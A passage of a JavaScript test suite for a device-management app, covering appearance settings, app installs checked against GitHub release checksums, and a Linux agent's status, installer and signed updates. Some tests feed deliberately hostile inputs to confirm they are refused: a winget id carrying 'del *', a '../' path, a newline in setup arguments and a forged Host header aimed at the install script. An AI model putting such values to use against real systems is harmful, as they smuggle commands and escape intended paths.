      const repo = gh.repos[`${m[1]}/${m[2]}`];
      if (!repo) { res.writeHead(404, { 'Content-Type': 'application/json' }); return res.end('{"message":"Not Found"}'); }
      const assets = Object.entries(repo.files).map(([name, data]) => ({
        name, size: Buffer.byteLength(data), browser_download_url: repo.away?.[name] || `${gh.base}/download/${m[1]}/${m[2]}/${encodeURIComponent(name)}`,
      }));
      res.writeHead(200, { 'Content-Type': 'application/json' });
      return res.end(JSON.stringify({ tag_name: repo.tag, assets }));
    }
    m = /^\/download\/([^/]+)\/([^/]+)\/(.+)$/.exec(u.pathname);
    if (m) {
      res.writeHead(302, { Location: `${gh.base}/objects/${m[1]}/${m[2]}/${m[3]}` });
      return res.end();
    }
    m = /^\/objects\/([^/]+)\/([^/]+)\/(.+)$/.exec(u.pathname);
    const data = m && gh.repos[`${m[1]}/${m[2]}`]?.files[decodeURIComponent(m[3])];
    if (data === undefined) { res.writeHead(404); return res.end(); }
    res.writeHead(200, { 'Content-Type': 'application/octet-stream', 'Content-Length': Buffer.byteLength(data) });
    res.end(data);
  });
  await new Promise(r => server.listen(0, '127.0.0.1', r));
  gh.base = `http://127.0.0.1:${server.address().port}`;
  gh.close = () => new Promise(r => server.close(r));
  return gh;
}

test('1.29 text size: the look holds a text size (checked; kept only when it isn’t normal), for all devices and a device’s own', async () => {
  const s = await startServer('text129', 8795);
  try {
    const K = s.key;
    const laptop = app(K, 'laptop00129', 'Robin Laptop', 'windows', { 'X-Beam-App-Version': '1.20.0', ...from('100.64.29.5') });
    assert.equal((await s.req('GET', '/api/me', { headers: laptop })).status, 200);
    assert.ok((await s.req('GET', '/api/info', { headers: laptop })).json.features.includes('text-size'));
    const patchLook = look => s.req('PATCH', '/api/settings', { headers: json(laptop), body: JSON.stringify({ appearance: look }) });
    let r = await patchLook({ theme: 'dark', accent: null, text: 'larger' });
    assert.equal(r.status, 200, r.body);
    assert.deepEqual((await s.req('GET', '/api/settings', { headers: laptop })).json.appearance, { theme: 'dark', accent: null, text: 'larger' });
    r = await patchLook({ theme: 'dark', accent: null, text: 'normal' });
    assert.deepEqual((await s.req('GET', '/api/settings', { headers: laptop })).json.appearance, { theme: 'dark', accent: null }, 'normal is the default: not kept');
    for (const text of ['huge', 3, '']) assert.equal((await patchLook({ theme: 'auto', text })).status, 400, `text ${JSON.stringify(text)}`);
    // A device's own look, its text size with it
    r = await s.req('PUT', '/api/devices/me/settings', { headers: json(laptop), body: JSON.stringify({ appearance: { theme: 'light', accent: '#2563EB', text: 'small' } }) });
    assert.equal(r.status, 204, r.body);
    const me = (await s.req('GET', '/api/devices', { headers: laptop })).json.devices.find(d => d.id === 'laptop00129');
    assert.deepEqual(me.settings.appearance, { theme: 'light', accent: '#2563eb', text: 'small' });
  } finally { await s.stop(); }
});

test('1.27 appearance: the look for all devices (checked, in the hello, at once to background streams) and a device’s own (set only by itself, listed, kept)', async () => {
  let s = await startServer('look127', 8795);
  try {
    const K = s.key;
    const pc = app(K, 'lookpc00127', 'Robin PC', 'windows', { 'X-Beam-App-Version': '1.19.0', ...from('100.64.27.2') });
    const phone = app(K, 'lookph00127', 'Robin Phone', 'android', from('100.64.27.3'));
    for (const h of [pc, phone]) assert.equal((await s.req('GET', '/api/me', { headers: h })).status, 200);
    assert.ok((await s.req('GET', '/api/info', { headers: pc })).json.features.includes('appearance'));
    const patch = body => s.req('PATCH', '/api/settings', { headers: json(phone), body: JSON.stringify(body) });
    for (const bad of [{ theme: 'sepia' }, { accent: 'red' }, { accent: '#12345' }, { theme: 'dark', extra: 1 }, 'dark', []]) {
      assert.equal((await patch({ appearance: bad })).status, 400, `refused: ${JSON.stringify(bad)}`);
    }
    // The look for all devices: any signed-in device; a background stream (an app not on screen) hears it at once
    const st = await openEvents(s.port, pc, '/api/events?mode=background');
    const hello = await st.wait('hello');
    assert.equal(hello.data.appearance, null, 'none yet');
    const at = st.events.length;
    const r = await patch({ appearance: { theme: 'dark', accent: '#0E7C86' } });
    assert.equal(r.status, 200, r.body);
    assert.deepEqual(r.json.appearance, { theme: 'dark', accent: '#0e7c86' }, 'kept in lower case');
    const ev = await waitFor(() => st.events.slice(at).find(e => e.event === 'settings'), 3000);
    assert.deepEqual(ev.data.appearance, { theme: 'dark', accent: '#0e7c86' }, 'at once on a background stream');
    st.close();
    const st2 = await openEvents(s.port, phone);
    assert.deepEqual((await st2.wait('hello')).data.appearance, { theme: 'dark', accent: '#0e7c86' }, 'in the next hello');
    st2.close();
    // A device's own: only that device sets it; listed with it; null drops it
    const put = (h, id, body) => s.req('PUT', `/api/devices/${id}/settings`, { headers: json(h), body: JSON.stringify(body) });
    assert.equal((await put(phone, 'lookpc00127', { appearance: { theme: 'light', accent: null } })).status, 403, 'not another device’s');
    assert.equal((await put(pc, 'me', { appearance: { accent: '#b45309' } })).status, 204);
    const own = async id => (await s.req('GET', '/api/devices', { headers: phone })).json.devices.find(d => d.id === id).settings;
    assert.deepEqual(await own('lookpc00127'), { phoneNotifications: false, appearance: { theme: 'auto', accent: '#b45309' } });
    assert.deepEqual(await own('lookph00127'), { phoneNotifications: false }, 'the others have none');
    assert.equal((await put(pc, 'me', {})).status, 400, 'nothing to set');
    assert.equal((await put(pc, 'me', { appearance: { theme: 'dusk' } })).status, 400);
    assert.equal((await put(pc, 'me', { appearance: null })).status, 204);
    assert.deepEqual(await own('lookpc00127'), { phoneNotifications: false }, 'dropped');
    assert.equal((await put(pc, 'me', { appearance: { theme: 'light', accent: '#d12b2b' } })).status, 204);
    // Kept across a restart (both)
    await sleep(1500); // (saves are merged within a second)
    await s.stop();
    s = await startServer('look127', 8795, { keep: true });
    assert.deepEqual((await own('lookpc00127')).appearance, { theme: 'light', accent: '#d12b2b' }, 'its own, kept');
    assert.deepEqual((await s.req('GET', '/api/settings', { headers: pc })).json.appearance, { theme: 'dark', accent: '#0e7c86' }, 'all devices’, kept');
    assert.equal((await patch({ appearance: null })).status, 200);
    assert.equal((await s.req('GET', '/api/settings', { headers: pc })).json.appearance, null, 'and cleared');
  } finally { await s.stop(); }
});

test('1.21 apps on every PC: from GitHub (checked against its release’s checksum), a file or winget; the PCs asked (offline ones when they connect), their reports, a new version, uninstall, remove', async () => {
  const sha = b => crypto.createHash('sha256').update(b).digest('hex');
  const gh = await fakeGithub();
  const exe = Buffer.concat([Buffer.from('MZ'), crypto.randomBytes(70000)]);
  gh.repos['robin/Slate'] = { tag: 'v0.3.0', files: { 'Slate.exe': exe, 'Slate.exe.sha256': `${sha(exe)}  Slate.exe\n` } };
  gh.repos['robin/Bad'] = { tag: 'v1.0.0', files: { 'Bad.exe': exe, 'Bad.exe.sha256': `${'0'.repeat(64)}  Bad.exe\n` } };
  gh.repos['robin/Linux'] = { tag: 'v1.0.0', files: { 'tool-linux-x64.tar.gz': 'x' } };
  gh.repos['robin/Away'] = { tag: 'v1.0.0', files: { 'Away.exe': exe }, away: { 'Away.exe': 'http://127.0.0.1:1/Away.exe' } };
  gh.repos['robin/Plain'] = { tag: 'v2.0', files: { 'plain-win-x64.zip': 'PK-zip', 'plain-macos.zip': 'PK' } };
  const s = await startServer('apps121', 8795, { env: { BEAM_GITHUB_API: gh.base } });
  try {
    const K = s.key;
    const laptop = app(K, 'laptop00121', 'Robin Laptop', 'windows', { 'X-Beam-App-Version': '1.16.0', ...from('100.64.24.5') });
    const shop = app(K, 'shoppc00121', 'Shop Desktop', 'windows', { 'X-Beam-App-Version': '1.16.0', ...from('100.64.24.2') });
    const old = app(K, 'oldpc000121', 'Old PC', 'windows', { 'X-Beam-App-Version': '1.15.0', ...from('100.64.24.3') });
    const phone = app(K, 'phone000121', 'Robin Phone', 'android', { 'X-Beam-App-Version': '1.13.0', ...from('100.64.24.4') });
    for (const h of [laptop, shop, old, phone]) assert.equal((await s.req('GET', '/api/me', { headers: h })).status, 200);
    assert.ok((await s.req('GET', '/api/info', { headers: laptop })).json.features.includes('apps'));
    const devs = (await s.req('GET', '/api/devices', { headers: laptop })).json.devices;
    assert.deepEqual(['laptop00121', 'shoppc00121', 'oldpc000121', 'phone000121'].map(id => devs.find(d => d.id === id).can.apps), [true, true, false, false], 'can.apps: the Windows app 1.16 or later');
    const list = async () => (await s.req('GET', '/api/apps', { headers: phone })).json.apps;
    const ready = id => waitFor(async () => { const a = (await list()).find(x => x.id === id); return a && a.state !== 'fetching' ? a : null; }, 8000);
    // (the server's log comes through a pipe of its own: a line can arrive after the answer it was written before)
    const logged = re => waitFor(() => re.test(s.out), 5000).then(() => true, () => false);
    const add = async (body, status = 201) => { const r = await post(s, '/api/apps', body, laptop); assert.equal(r.status, status, r.body); return r.json; };

    // From GitHub: the release's Slate.exe through a redirect, matching its Slate.exe.sha256.
    const added = await add({ github: 'https://github.com/robin/Slate' });
    assert.equal(added.app.state, 'fetching');
    const slateId = added.app.id;
    let slate = await ready(slateId);
    assert.deepEqual(pick(slate, ['name', 'kind', 'source', 'version', 'state', 'checksum']), { name: 'Slate', kind: 'github', source: 'robin/Slate', version: '0.3.0', state: 'ready', checksum: 'Slate.exe.sha256' });
    assert.deepEqual(slate.file, { name: 'Slate.exe', size: exe.length, sha256: sha(exe), type: 'exe' });
    let r = await s.req('GET', `/api/apps/${slateId}/file`, { headers: shop, raw: true });
    assert.ok(r.status === 200 && r.body.equals(exe), 'the PCs download it from here');
    assert.ok(await logged(/Robin Laptop added the app Slate \(GitHub robin\/Slate\)/), "logged: /Robin Laptop added the app Slate \\(GitHub robin\\/Slate\\)/");
    assert.ok(await logged(/Slate 0\.3\.0: Slate\.exe \([^)]+\) fetched from GitHub robin\/Slate, matching the SHA-256 in Slate\.exe\.sha256/), "logged: /Slate 0\\.3\\.0: Slate\\.exe \\([^)]+\\) fetched from GitHub robin\\/Slate, matching the SHA-256 in Slate\\.exe\\.sha256/");
    assert.match((await add({ github: 'robin/slate' }, 409)).error, /one of Beam's apps already/);
    assert.match((await add({ github: 'not a repo' }, 400)).error, /owner\/repo/);
    // Refused: a checksum that doesn't match, no release, no Windows file, a file somewhere other than GitHub.
    const failed = async (repo, why) => {
      const a = await ready((await add({ github: repo })).app.id);
      assert.equal(a.state, 'failed', repo);
      assert.match(a.error, why, repo);
      assert.equal(a.file, null);
    };
    await failed('robin/Bad', /Bad\.exe doesn't match the SHA-256 its release publishes/);
    await failed('robin/None', /no published release/);
    await failed('robin/Linux', /has no Windows file/);
    await failed('robin/Away', /only downloads from GitHub, not 127\.0\.0\.1:1/);
    assert.ok(!fs.readdirSync(path.join(s.data, 'app-files'), { recursive: true }).some(f => /Bad|Away|incoming/.test(f)), 'nothing of those kept');
    // No checksum published: still fetched (and it says so); the Windows .zip, not the Mac one.
    const plain = await ready((await add({ github: 'robin/Plain' })).app.id);
    assert.deepEqual([plain.state, plain.version, plain.file.name, plain.file.type, plain.checksum], ['ready', '2.0', 'plain-win-x64.zip', 'zip', null]);
    // A file sent here, and winget.
    r = await s.req('PUT', '/api/apps/file?name=tool-setup.msi&label=Tool&version=1.2', { headers: { ...laptop, 'Content-Type': 'application/octet-stream' }, body: Buffer.from('MSI file') });
    assert.equal(r.status, 201, r.body);
    const tool = r.json.app;
    assert.deepEqual([tool.kind, tool.name, tool.version, tool.file.name, tool.file.type, tool.file.size], ['file', 'Tool', '1.2', 'tool-setup.msi', 'msi', 8]);
    assert.equal((await s.req('PUT', '/api/apps/file?name=notes.txt', { headers: { ...laptop, 'Content-Type': 'application/octet-stream' }, body: 'x' })).status, 400, 'only .exe, .msi and .zip');
    const zip = (await add({ winget: '7zip.7zip' })).app;
    assert.deepEqual([zip.kind, zip.name, zip.source, zip.state, zip.file], ['winget', '7zip', '7zip.7zip', 'ready', null]);
    assert.equal((await add({ winget: 'x; del *' }, 400)).error.includes('package id'), true);
    // Its settings: a zip's program, a setup's switches; nothing that leaves the folder or adds a line.
    assert.equal((await s.req('PATCH', `/api/apps/${plain.id}`, { headers: json(laptop), body: JSON.stringify({ run: '../x.exe' }) })).status, 400);
    assert.equal((await s.req('PATCH', `/api/apps/${tool.id}`, { headers: json(laptop), body: JSON.stringify({ args: '/S\n/D' }) })).status, 400);
    r = await s.req('PATCH', `/api/apps/${plain.id}`, { headers: json(laptop), body: JSON.stringify({ run: 'bin\\plain.exe', name: 'Plain tool' }) });
    assert.deepEqual([r.status, r.json.app.run, r.json.app.name], [200, 'bin/plain.exe', 'Plain tool']);

    // Install on every PC that can: the laptop now, the shop when it connects; an old app or a phone can't.
    const lst = await openEvents(s.port, laptop);
    await lst.wait('hello');
    r = await post(s, `/api/apps/${slateId}/install`, { devices: 'all' }, phone);
    assert.equal(r.status, 200, r.body);
    assert.deepEqual([r.json.asked.sort(), r.json.cannot], [['Robin Laptop', 'Shop Desktop'], []]);
    assert.equal((await lst.wait('app-install')).data.id, slateId);
    assert.match((await post(s, `/api/apps/${slateId}/install`, { devices: ['oldpc000121', 'phone000121'] }, laptop)).json.error, /Old PC, Robin Phone can’t install apps \(that needs Beam for Windows 1\.16\.0 or later, or the work agent 1\.4\.0\)/);
    assert.ok(await logged(/Robin Phone asked (Robin Laptop, Shop Desktop|Shop Desktop, Robin Laptop) to install Slate 0\.3\.0/), "logged: /Robin Phone asked (Robin Laptop, Shop Desktop|Shop Desktop, Robin Laptop) to install Slate 0\\.3\\.0/");
    const report = (h, body) => post(s, '/api/devices/me/apps', { id: slateId, ...body }, h);
    assert.equal((await report(laptop, { state: 'asked' })).status, 204);
    assert.equal((await list()).find(a => a.id === slateId).on.laptop00121.state, 'asked');
    assert.equal((await report(laptop, { state: 'installed', version: '0.3.0' })).status, 204);
    assert.equal((await report(laptop, { state: 'sideways' })).status, 400);
    slate = (await list()).find(a => a.id === slateId);
    assert.deepEqual(pick(slate.on.laptop00121, ['state', 'version']), { state: 'installed', version: '0.3.0' });
    assert.equal(slate.on.shoppc00121.state, 'pending', 'the shop: asked when it connects');
    assert.ok(await logged(/Robin Laptop installed Slate 0\.3\.0/), "logged: /Robin Laptop installed Slate 0\\.3\\.0/");
    const sst = await openEvents(s.port, shop);
    assert.equal((await sst.wait('app-install')).data.id, slateId, 'asked as it connected');
    assert.equal((await report(shop, { state: 'failed', error: 'no room on C:' })).status, 204);
    assert.ok(await logged(/Shop Desktop couldn't install Slate: no room on C:/), "logged: /Shop Desktop couldn't install Slate: no room on C:/");
    // What the laptop has at its start: Slate updated itself (its own version now).
    assert.equal((await s.req('PUT', '/api/devices/me/apps', { headers: json(laptop), body: JSON.stringify({ apps: [{ id: slateId, version: '0.3.1' }] }) })).status, 204);
    assert.equal((await list()).find(a => a.id === slateId).on.laptop00121.version, '0.3.1');

    // A new release: fetched on Check, and offered to the PCs that have it.
    const exe2 = Buffer.concat([Buffer.from('MZ'), crypto.randomBytes(5000)]);
    gh.repos['robin/Slate'] = { tag: 'v0.4.0', files: { 'Slate.exe': exe2, 'Slate.exe.sha256': `${sha(exe2)}  Slate.exe\n` } };
    r = await post(s, `/api/apps/${slateId}/check`, {}, laptop);
    assert.deepEqual([r.status, r.json.app.version, r.json.app.file.sha256], [200, '0.4.0', sha(exe2)]);
    // (the event goes out before the answer, but can arrive after it: Linux CI, 2026-10-08)
    assert.ok(await lst.wait('app-install', d => d.id === slateId && d.update === true), 'the laptop is offered the new one');
    assert.deepEqual(pick((await list()).find(a => a.id === slateId).on.laptop00121, ['state', 'version']), { state: 'pending', version: '0.3.1' });
    r = await s.req('GET', `/api/apps/${slateId}/file`, { headers: shop, raw: true });
    assert.ok(r.body.equals(exe2), 'the new file in place of the old');
    assert.deepEqual(fs.readdirSync(path.join(s.data, 'app-files', slateId)), ['Slate.exe']);
    assert.equal((await report(laptop, { state: 'installed', version: '0.4.0' })).status, 204);

    // Uninstall from the laptop: asked, then gone once it says so; removed there by hand: gone too.
    r = await post(s, `/api/apps/${slateId}/uninstall`, { devices: ['laptop00121'] }, phone);
    assert.deepEqual([r.status, r.json.asked], [200, ['Robin Laptop']]);
    assert.equal((await lst.wait('app-uninstall')).data.id, slateId);
    assert.equal((await list()).find(a => a.id === slateId).on.laptop00121.state, 'removing');
    assert.equal((await report(laptop, { state: 'removed' })).status, 204);
    assert.equal((await list()).find(a => a.id === slateId).on.laptop00121, undefined);
    assert.ok(await logged(/Robin Laptop uninstalled Slate/), "logged: /Robin Laptop uninstalled Slate/");
    assert.equal((await post(s, `/api/apps/${slateId}/uninstall`, { devices: ['laptop00121'] }, phone)).status, 409, 'not there');
    await report(laptop, { state: 'installed', version: '0.4.0' });
    await s.req('PUT', '/api/devices/me/apps', { headers: json(laptop), body: JSON.stringify({ apps: [] }) });
    assert.equal((await list()).find(a => a.id === slateId).on.laptop00121, undefined, 'removed there by hand');

    // A sign-in for this browser session only can't add apps or ask PCs to install them.
    await post(s, '/api/password', { password: 'apps pass' }, laptop);
    const login = await post(s, '/api/login', { secret: 'apps pass', remember: false }, { ...sameOrigin, Cookie: 'beam_device_id=borrowed121' });
    assert.equal(login.status, 204);
    const borrowed = cookie(cookieValue(login), 'borrowed121', { ...sameOrigin, 'X-Beam-Platform': 'web', 'X-Beam-Device': 'Library PC' });
    r = await post(s, '/api/apps', { winget: 'Git.Git' }, borrowed);
    assert.deepEqual([r.status, r.json.reason], [403, 'temporary'], r.body);
    assert.equal((await post(s, `/api/apps/${slateId}/install`, { devices: 'all' }, borrowed)).status, 403);

    // Kept across a restart; removing an app takes its file from the server.
    await s.stop();
    const s2 = await startServer('apps121', 8795, { env: { BEAM_GITHUB_API: gh.base }, keep: true });
    try {
      const names = (await s2.req('GET', '/api/apps', { headers: laptop })).json.apps.map(a => a.name).sort();
      assert.deepEqual(names, ['7zip', 'Away', 'Bad', 'Linux', 'None', 'Plain tool', 'Slate', 'Tool']);
      assert.equal((await s2.req('DELETE', `/api/apps/${tool.id}`, { headers: laptop })).status, 204);
      assert.ok(!fs.existsSync(path.join(s2.data, 'app-files', tool.id)), 'its file is gone');
      assert.equal((await s2.req('GET', `/api/apps/${tool.id}/file`, { headers: laptop })).status, 404);
    } finally { await s2.stop(); }
    lst.close();
    sst.close();
  } finally {
    await s.stop();
    await gh.close();
  }
});

// ---------------------------------------------------------------- 1.22 Beam for Linux
// The command-line client as an app: linux/build.mjs makes it into dist/beam-linux.js, signed (here with a throwaway key,
// never the real one), and `beam agent` is what its service runs.

const LINUX_KEY = path.join(TMP, 'linux-update-key.pem');
const buildLinux = dist => execFileSync(process.execPath, [path.join(ROOT, 'linux', 'build.mjs'), '--out', dist], { env: cleanEnv({ BEAM_UPDATE_KEY: LINUX_KEY }), stdio: 'pipe' });
// Another build of it in dist, as linux/build.mjs leaves one: the file, then its signed sidecar.
function publishLinux(dist, text, version, key = LINUX_KEY) {
  const file = path.join(dist, 'beam-linux.js');
  fs.writeFileSync(`${file}.tmp`, text);
  execFileSync(process.execPath, [path.join(ROOT, 'windows', 'update-key.mjs'), 'sign', `${file}.tmp`, version, `${file}.json.tmp`, 'linux'], { env: cleanEnv({ BEAM_UPDATE_KEY: key }), stdio: 'pipe' });
  fs.renameSync(`${file}.tmp`, file);
  fs.renameSync(`${file}.json.tmp`, `${file}.json`);
}

test('1.22 Beam for Linux on the server: its status (model, start, temperature, a Pi’s power), too hot and under-voltage alerted once, the installer and the app without a sign-in, its signed updates', async () => {
  const s = await startServer('linux122', 8797);
  try {
    const K = s.key;
    const admin = app(K, 'admin000122', 'Admin', 'windows', from('100.64.40.1'));
    const pi = app(K, 'pi000000122', 'Garage Pi', 'linux', { 'X-Beam-App-Version': '1.0.0', 'X-Beam-Profile': 'ab'.repeat(16), ...from('100.64.40.2') });
    assert.ok((await s.req('GET', '/api/info', { headers: admin })).json.features.includes('linux'));
    const put = (headers, body) => s.req('PUT', '/api/devices/me/status', { headers: json(headers), body: JSON.stringify(body) });
    const booted = Date.now() - 3600e3;
    let r = await put(pi, { os: 'Raspberry Pi OS 12 (bookworm)', model: 'Raspberry Pi 5 Model B Rev 1.0', bootedAt: booted, temperature: 52.36, throttled: { now: [], sinceBoot: [] }, storage: { free: 20e9, total: 60e9 } });
    assert.equal(r.status, 204, r.body);
    const dev = (await s.req('GET', '/api/devices', { headers: admin })).json.devices.find(d => d.id === 'pi000000122');
    assert.equal(dev.platform, 'linux');
    assert.equal(dev.appVersion, '1.0.0');
    assert.deepEqual(pick(dev.status, ['os', 'model', 'bootedAt', 'temperature', 'throttled']),
      { os: 'Raspberry Pi OS 12 (bookworm)', model: 'Raspberry Pi 5 Model B Rev 1.0', bootedAt: booted, temperature: 52.4, throttled: { now: [], sinceBoot: [] } });
    assert.equal(dev.can.log, true, 'Beam for Linux sends its log when asked');
    for (const bad of [{ temperature: '52' }, { temperature: 200 }, { model: '' }, { bootedAt: 'yesterday' }, { bootedAt: Date.now() + 7 * 86400e3 },
      { throttled: { now: ['melting'], sinceBoot: [] } }, { throttled: { now: [] } }]) {
      assert.equal((await put(pi, bad)).status, 400, JSON.stringify(bad));
    }
    // Too hot: once, and again only after it cooled below 70 °C. A power supply too weak: once per start of the Pi.
    const hardware = async () => (await s.req('GET', '/api/alerts', { headers: admin })).json.alerts.filter(a => a.kind === 'hardware');
    await put(pi, { temperature: 84.6, throttled: { now: ['softLimit'], sinceBoot: ['softLimit'] } });
    await put(pi, { temperature: 86 });
    let got = await hardware();
    assert.equal(got.length, 1);
    assert.equal(got[0].text, 'Garage Pi is too hot: 85 °C, and it is slowing itself down');
    assert.equal(got[0].device, 'pi000000122');
    await put(pi, { temperature: 75 });
    await put(pi, { temperature: 81 });
    assert.equal((await hardware()).length, 1, 'not again until it cooled down');
    await put(pi, { temperature: 60, throttled: { now: [], sinceBoot: [] } });
    await put(pi, { temperature: 80 });
    assert.equal((await hardware()).length, 2);
    await put(pi, { temperature: 50, throttled: { now: [], sinceBoot: ['undervoltage'] } });
    await put(pi, { throttled: { now: ['undervoltage'], sinceBoot: ['undervoltage'] } });
    got = await hardware();
    assert.equal(got.length, 3, 'under-voltage once per start');
    assert.match(got[0].text, /^Garage Pi's power supply is too weak: under-voltage since it started/);
    await put(pi, { bootedAt: booted + 3000e3 });
    assert.equal((await hardware()).length, 4, 'and again after it started again');
    assert.ok((await s.req('PATCH', '/api/settings', { headers: json(admin), body: JSON.stringify({ alerts: { hardware: false } }) })).status < 300);
    await put(pi, { temperature: 90 });
    assert.equal((await hardware()).length, 4, 'turned off: only in the log');
    assert.match(s.out, /Garage Pi is too hot: 90 °C/);

    // The installer and the app need no sign-in (that's how a new computer gets them); the script has this Beam's address.
    r = await s.req('GET', '/install/linux');
    assert.equal(r.status, 200);
    assert.match(r.headers['content-type'], /^text\/plain/);
    assert.ok(r.body.includes(`local beam_url='http://127.0.0.1:${s.port}'`), 'its own address in it');
    assert.ok(!r.body.includes('__BEAM_URL__'));
    // (2026-10-21) Plain ASCII: on a Pi whose locale isn't UTF-8, bash read "$beam_url…" as a variable "beam_urlâ"
    // and set -u stopped the install.
    assert.ok(!/[^\x00-\x7f]/.test(r.body), `the installer is plain ASCII: ${(r.body.match(/.*[^\x00-\x7f].*/) || [''])[0].trim().slice(0, 80)}`);
    r = await s.req('GET', '/install/linux', { headers: { ...from('100.64.40.3'), 'X-Forwarded-Host': 'beam.example.ts.net', 'X-Forwarded-Proto': 'https' } });
    assert.ok(r.body.includes('local beam_url=\'https://beam.example.ts.net\''), 'the name tailscale serve was asked for');
    assert.equal((await s.req('GET', '/install/linux', { headers: { Host: 'evil.example:80:80' } })).status, 403, 'only a plain host name goes into a script');
    // (audit 2026-10-11 S-9) Never over plain http on a local network (the script, nor the app it fetches); a Tailscale
    // address is fine (WireGuard underneath).
    for (const p of ['/install/linux', '/install/linux/beam.js']) {
      r = await s.req('GET', p, { headers: { Host: '192.168.1.20:8765' } });
      assert.deepEqual([r.status, /https address/.test(r.body)], [403, true], p);
    }
    r = await s.req('GET', '/install/linux', { headers: { Host: '100.101.102.103:8765' } });
    assert.ok(r.body.includes('local beam_url=\'http://100.101.102.103:8765\''), 'a Tailscale address');
    if (process.platform === 'linux') {
      fs.writeFileSync(path.join(TMP, 'install-linux.sh'), (await s.req('GET', '/install/linux')).body);
      const check = spawnSync('bash', ['-n', path.join(TMP, 'install-linux.sh')], { encoding: 'utf8' });
      assert.equal(check.status, 0, check.stderr);
    }
    assert.equal((await s.req('GET', '/install/linux/beam.js')).status, 404, 'not built yet');
    buildLinux(s.dist);
    r = await s.req('GET', '/install/linux/beam.js');
    assert.equal(r.status, 200);
    const key = /^const UPDATE_KEY = '([A-Za-z0-9+/]{86}==)';$/m.exec(r.body)?.[1];
    assert.ok(key, 'the build carries the public half of its update key');
    assert.equal((await s.req('GET', '/api/info', { headers: admin })).json.apps.linux, true);
    // Its updates: offered with a signature for Linux (the same one read as a Windows update doesn't pass), downloaded signed in.
    const offer = (await s.req('GET', '/api/updates', { headers: pi })).json.linux;
    assert.equal(offer.url, '/download/linux');
    assert.equal(offer.version, /^const VERSION = '(.+)';$/m.exec(r.body)[1]);
    assert.equal(offer.sha256, crypto.createHash('sha256').update(r.body).digest('hex'));
    const xy = Buffer.from(key, 'base64');
    const pub = crypto.createPublicKey({ key: { kty: 'EC', crv: 'P-256', x: xy.subarray(0, 32).toString('base64url'), y: xy.subarray(32).toString('base64url') }, format: 'jwk' });
    const signed = prefix => crypto.verify('sha256', Buffer.from(`${prefix}\n${offer.version}\n${offer.sha256}\n${offer.size}`), { key: pub, dsaEncoding: 'ieee-p1363' }, Buffer.from(offer.sig, 'base64'));
    assert.ok(signed('beam-linux-update'));
    assert.ok(!signed('beam-windows-update'));
    assert.equal((await s.req('GET', '/download/linux')).status, 401, 'updates need a sign-in');
    r = await s.req('GET', '/download/linux', { headers: pi, raw: true });
    assert.equal(r.status, 200);
    assert.equal(crypto.createHash('sha256').update(r.body).digest('hex'), offer.sha256);
  } finally { await s.stop(); }
});

test('1.22 Beam for Linux: the agent says how the computer is, sends its log (never a message’s text), and updates itself only to a newer build signed with its key', async () => {
  const s = await startServer('agent122', 8798);
  const runs = [];
  try {
    const K = s.key;
    const admin = app(K, 'admin000123', 'Admin');
    const home = homeDir('agent122');
    // A stand-in for a Raspberry Pi 5's / (Raspberry Pi OS says it's Debian; /etc/rpi-issue tells)
    const root = path.join(TMP, 'pi-root');
    for (const [f, text] of Object.entries({
      'etc/os-release': 'PRETTY_NAME="Debian GNU/Linux 12 (bookworm)"\nNAME="Debian GNU/Linux"\nVERSION_ID="12"\nVERSION_CODENAME=bookworm\nID=debian\n',
      'etc/rpi-issue': 'Raspberry Pi reference 2024-11-19\n',
      'etc/machine-id': '0123456789abcdef0123456789abcdef\n',
      'proc/device-tree/model': 'Raspberry Pi 5 Model B Rev 1.0\0',
      'proc/stat': 'cpu  1 2 3 4\nbtime 1760000000\nprocesses 1\n',
      'sys/class/thermal/thermal_zone0/type': 'cpu-thermal\n',
      'sys/class/thermal/thermal_zone0/temp': '52350\n',
    })) {
      fs.mkdirSync(path.dirname(path.join(root, f)), { recursive: true });
      fs.writeFileSync(path.join(root, f), text);
    }
    // Put where linux/install.sh puts it, signed in as the installer does it (BEAM_APP=linux).
    buildLinux(s.dist);
    const source = fs.readFileSync(path.join(s.dist, 'beam-linux.js'), 'utf8');
    const version = /^const VERSION = '(.+)';$/m.exec(source)[1];
    const installed = path.join(home, '.local', 'share', 'beam', 'beam.js');
    fs.mkdirSync(path.dirname(installed), { recursive: true });
    fs.writeFileSync(path.join(path.dirname(installed), 'package.json'), '{ "type": "commonjs" }\n');
    fs.writeFileSync(installed, source);
    let r = await cli(['setup', `http://127.0.0.1:${s.port}/?key=${K}`, '--name', 'Garage Pi'], { home, env: { BEAM_APP: 'linux' } });
    assert.equal(r.code, 0, r.out);
    assert.equal(cliConfig(home).app, 'linux');
    const id = cliConfig(home).deviceId;
    const agentEnv = cleanEnv({ HOME: home, USERPROFILE: home, XDG_STATE_HOME: path.join(home, '.local', 'state'), BEAM_TEST_LINUX_ROOT: root, BEAM_TEST_THROTTLED: 'throttled=0x50000', BEAM_TEST_AGENT_PAUSE: '100' });
    const startAgent = () => {
      const child = spawn(process.execPath, [installed, 'agent', '--no-copy', '--no-notify'], { env: agentEnv, stdio: ['ignore', 'pipe', 'pipe'], windowsHide: true });
      children.add(child);
      const run = { child, out: '', exited: new Promise(resolve => child.on('exit', code => { children.delete(child); resolve(code); })) };
      child.stdout.on('data', d => { run.out += d; });
      child.stderr.on('data', d => { run.out += d; });
      runs.push(run);
      return run;
    };
    let agent = startAgent();
    const device = () => s.req('GET', '/api/devices', { headers: admin }).then(x => x.json.devices.find(d => d.id === id));
    const dev = await waitFor(async () => { const d = await device(); return d?.status?.temperature !== undefined && d; }, 15000);
    assert.deepEqual(pick(dev, ['name', 'platform', 'appVersion']), { name: 'Garage Pi', platform: 'linux', appVersion: version });
    assert.deepEqual(pick(dev.status, ['os', 'model', 'bootedAt', 'temperature', 'throttled']), {
      os: 'Raspberry Pi OS 12 (bookworm)', model: 'Raspberry Pi 5 Model B Rev 1.0', bootedAt: 1760000000000, temperature: 52.4,
      throttled: { now: [], sinceBoot: ['undervoltage', 'throttled'] },
    });
    assert.ok(dev.status.storage.total > 0, 'its disk');
    assert.match((await s.req('GET', '/api/alerts', { headers: admin })).json.alerts[0].text, /^Garage Pi's power supply is too weak/);
    // its log, from anywhere; a message's text is never in it
    r = await post(s, `/api/devices/${id}/log`, {}, admin);
    assert.equal(r.status, 200, r.body);
    assert.equal(r.json.name, 'beam.log');
    assert.match(r.json.text, /Beam for Linux \S+ on Raspberry Pi OS 12 \(bookworm\), Raspberry Pi 5 Model B Rev 1\.0/);
    const t = await sendText(s, admin, 'the garage door code is 4321', [id]);
    await waitFor(async () => (await s.req('GET', `/api/items/${t.id}`, { headers: admin })).json.delivered?.[id], 10000);
